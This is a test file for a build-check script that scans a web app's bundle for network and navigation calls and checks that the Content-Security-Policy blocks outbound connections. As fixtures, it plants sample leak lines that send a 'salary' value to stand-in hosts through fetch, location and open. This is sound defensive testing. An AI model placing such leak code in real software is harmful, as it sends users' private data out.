import { spawnSync } from 'node:child_process'
import { mkdirSync, mkdtempSync, readFileSync, rmSync, symlinkSync, writeFileSync } from 'node:fs'
import os from 'node:os'
import path from 'node:path'
import { afterAll, describe, expect, it } from 'vitest'
import { ALLOWED, FORBIDDEN, findForbidden, findPolicyProblems } from './check-bundle.mjs'

const file = (name, text) => ({ name, text })

describe('findForbidden', () => {
  it('finds nothing in clean files', () => {
    expect(findForbidden([file('a.js', 'const x = 1')], {})).toEqual([])
  })

  it('names the file and the text around a token that is not allowed', () => {
    const code =
      'x();'.repeat(30) + 'fetch("https://example.com/?q=" + salary)' + 'y();'.repeat(30)
    const problems = findForbidden([file('assets/a.js', code)], {})
    expect(problems).toHaveLength(1)
    expect(problems[0]).toContain('assets/a.js')
    expect(problems[0]).toContain('"fetch("')
    expect(problems[0]).toContain('fetch("https://example.com/')
    expect(problems[0].length).toBeLessThan(200)
  })

  it('looks for every token in the list', () => {
    for (const token of FORBIDDEN) {
      const problems = findForbidden([file('a.js', `x ${token} y`)], {}, [token])
      expect(problems, token).toHaveLength(1)
      expect(problems[0]).toContain(`"${token}"`)
    }
  })

  it('catches the bare ways to navigate that a dotted name would miss', () => {
    for (const code of [
      'location = "https://x.test/?s=" + salary',
      'location.search = "?s=" + salary',
      'self.location = url',
      'globalThis.location = url',
      'open("https://x.test/?s=" + salary)',
    ]) {
      expect(findForbidden([file('a.js', code)], {}).length, code).toBeGreaterThan(0)
    }
  })

  describe('allowances are exact counts over all the files', () => {
    const allowed = { 'location.href': 2 }
    const forbidden = ['location.href']

    it('accepts exactly the allowed number', () => {
      expect(
        findForbidden(
          [file('a.js', 'a.location.href'), file('b.js', 'b.location.href')],
          allowed,
          forbidden,
        ),
      ).toEqual([])
    })

    it('reports the use past the allowance, with its file', () => {
      const problems = findForbidden(
        [file('a.js', 'a.location.href'), file('b.js', 'b.location.href c.location.href')],
        allowed,
        forbidden,
      )
      expect(problems).toHaveLength(1)
      expect(problems[0]).toContain('b.js')
      expect(problems[0]).toContain('more than the 2 allowed')
    })

    it('reports fewer uses than allowed, and says to re-measure and update the allowance', () => {
      const problems = findForbidden([file('a.js', 'a.location.href')], allowed, forbidden)
      expect(problems).toHaveLength(1)
      expect(problems[0]).toContain('"location.href"')
      expect(problems[0]).toContain('1')
      expect(problems[0]).toContain('exactly 2')
      expect(problems[0]).toMatch(/re-measure/i)
      expect(problems[0]).toContain('ALLOWED')
    })

    it('reports an allowed token that has vanished altogether', () => {
      expect(findForbidden([file('a.js', 'nothing here')], allowed, forbidden)).toHaveLength(1)
    })
  })

  it('allows only what the build is known to carry', () => {
    expect(ALLOWED).toEqual({
      localStorage: 4,
      location: 2,
      'location.href': 1,
      postMessage: 1,
    })
    expect(Object.keys(ALLOWED).every((token) => FORBIDDEN.includes(token))).toBe(true)
  })

  it('is clean on text with exactly the allowed uses', () => {
    const text = [
      'localStorage '.repeat(4),
      // One of the two bare `location`s is inside `location.href`.
      'a.location.href ',
      'e={location:0} ',
      'port.postMessage(null)',
    ].join('')
    expect(findForbidden([file('a.js', text)])).toEqual([])
  })
})

describe('the two forbidden lists', () => {
  it('are the same in the source guard and in the build check', () => {
    const guard = readFileSync(path.join(import.meta.dirname, '..', 'src', 'privacy.test.ts'), 'utf8')
    const list = /const FORBIDDEN = \[([\s\S]*?)\n\]/.exec(guard)?.[1] ?? ''
    const tokens = [...list.matchAll(/'([^']+)'/g)].map((match) => match[1])
    expect(tokens).toEqual(FORBIDDEN)
  })
})

describe('findPolicyProblems', () => {
  const page = (policy) =>
    `<head><meta http-equiv="Content-Security-Policy" content="${policy}"></head>`

  it('accepts the policy as Vite writes it, with escaped quotes', () => {
    expect(
      findPolicyProblems(
        page("default-src &#39;self&#39;; connect-src &#39;none&#39;; object-src &#39;none&#39;"),
      ),
    ).toEqual([])
    expect(findPolicyProblems(page("default-src 'self'; connect-src 'none'"))).toEqual([])
  })

  it('fails without a policy', () => {
    expect(findPolicyProblems('<head><title>x</title></head>')).toEqual([
      'index.html: no Content-Security-Policy meta tag',
    ])
  })

  it('fails when connections are not shut', () => {
    expect(findPolicyProblems(page("default-src 'self'"))).toHaveLength(1)
    expect(findPolicyProblems(page("default-src 'self'; connect-src 'self'"))).toHaveLength(1)
    expect(findPolicyProblems(page("connect-src 'none' https://example.com"))).toHaveLength(1)
  })
})

describe('running the script', () => {
  const root = mkdtempSync(path.join(os.tmpdir(), 'check-bundle-'))
  afterAll(() => rmSync(root, { recursive: true, force: true }))

  const script = path.join(import.meta.dirname, 'check-bundle.mjs')
  const policy = `<meta http-equiv="Content-Security-Policy" content="connect-src &#39;none&#39;">`

  /** A fake `dist/` with an index.html and one script, returned with a symlink to the script. */
  function fixture(name, scriptText) {
    const dist = path.join(root, name, 'dist')
    mkdirSync(dist, { recursive: true })
    writeFileSync(path.join(dist, 'index.html'), policy)
    writeFileSync(path.join(dist, 'a.js'), scriptText)
    // Allowed uses, so the only problem is the one the test plants.
    const link = path.join(root, name, 'link.mjs')
    symlinkSync(script, link)
    return { dist, link }
  }

  const allowedUses = [
    'localStorage '.repeat(4),
    'a.location.href ',
    'e={location:0} ',
    'p.postMessage(null) ',
  ].join('')

  const run = (entry, dist) => spawnSync(process.execPath, [entry, dist], { encoding: 'utf8' })

  it('passes a clean build', () => {
    const { dist } = fixture('clean', allowedUses)
    const result = run(script, dist)
    expect(result.stderr).toBe('')
    expect(result.status).toBe(0)
    expect(result.stdout).toContain('clean')
  })

  it('fails a build with a forbidden token', () => {
    const { dist } = fixture('bad', allowedUses + 'fetch("https://x.test/?s=" + salary)')
    const result = run(script, dist)
    expect(result.status).toBe(1)
    expect(result.stderr).toContain('"fetch("')
  })

  it('still checks (and fails) when started through a symlink', () => {
    const { dist, link } = fixture('linked', allowedUses + 'fetch("https://x.test/?s=" + salary)')
    const result = run(link, dist)
    expect(result.status).toBe(1)
    expect(result.stderr).toContain('"fetch("')
  })

  it('says to build first when there is no dist folder', () => {
    const result = run(script, path.join(root, 'missing'))
    expect(result.status).toBe(1)
    expect(result.stderr).toContain('npm run build')
  })
})
